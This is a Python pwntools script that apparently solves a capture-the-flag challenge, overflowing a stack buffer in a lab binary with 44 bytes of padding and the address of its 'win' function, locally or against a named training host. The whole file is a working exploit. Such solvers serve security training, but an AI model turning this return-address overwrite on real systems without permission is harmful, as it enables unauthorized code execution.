from pwn import *
import argparse
import os

# ==========================================
# CONFIGURATION
# ==========================================

# File executable target

HOST = "chatelaine.cylabacademy.net"
PORT = 46989

exe = "./vuln" 
elf = ELF(exe)
context.binary = elf
context.arch = elf.arch
context.log_level = "debug"

# ==========================================
# ARGUMENT PARSER
# ==========================================

parser = argparse.ArgumentParser(
    description="Pwntools Solver"
)

parser.add_argument(
    "mode",
    choices=["local", "remote"],
    help="Execution mode"
)

args = parser.parse_args()

# ==========================================
# CONNECTION
# ==========================================

def start():

    if args.mode == "local":

        log.info("Starting local process")

        return process(exe)

    elif args.mode == "remote":

        log.info(f"Connecting to {HOST}:{PORT}")

        return remote(HOST, PORT)


# ==========================================
# EXPLOIT / SOLVER
# ==========================================

def exploit(io):
    
    offset = 44 # buffsize + saved ebp 4
    winAddr = elf.sym['win']
    
    payload = b"A" * offset + p32(winAddr)
    print(hex(winAddr))
        
    sleep(0.5)
        
    io.sendline(payload)
    
    res = io.recv(timeout=20)
    
    print(res)


# ==========================================
# MAIN
# ==========================================

def main():

    io = start()

    exploit(io)
    
    io.interactive()


if __name__ == "__main__":
    main()


